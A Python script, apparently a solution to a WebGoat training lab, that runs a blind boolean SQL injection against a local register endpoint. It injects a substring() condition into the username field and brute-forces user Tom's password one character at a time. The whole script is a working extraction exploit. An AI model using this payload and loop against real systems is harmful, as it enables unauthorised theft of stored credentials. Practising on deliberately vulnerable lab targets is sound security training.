import requests

str_list = [chr(i) for i in range(97, 123)]

# --------------- 完全用你的请求信息 ----------------
url = "http://127.0.0.1:8080/WebGoat/SqlInjectionAdvanced/register"

headers = {
    "Host": "127.0.0.1:8080",
    "Accept-Language": "zh-CN,zh;q=0.9",
    "X-Requested-With": "XMLHttpRequest",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
    "Accept": "*/*",
    "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
    "Origin": "http://127.0.0.1:8080",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Dest": "empty",
    "Referer": "http://127.0.0.1:8080/WebGoat/start.mvc?username=s21231321",
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive",
    "Cookie": "JSESSIONID=83A3BC5527D4C48032E2813B19B4C6C9"
}
password = ""
print("开始爆破 Tom 密码...")
for i in range(1, 25): # 猜 1~24 位
    for s in str_list:
        data = (
            f"username_reg=tom' and substring(password,{i},1)='{s}'-- "
            f"&email_reg=tom@tom.com"
            f"&password_reg=123"
            f"&confirm_password_reg=123"
        )
        res = requests.put(url, data=data, headers=headers, allow_redirects=False)
        if "already exists" in res.text:
            password += s
            print(f"第{i}位 → {s} | 当前密码：{password}")
            break  # 猜对，跳下一位

print("\n========================")
print("✅ Tom 密码爆破完成：", password)
print("========================")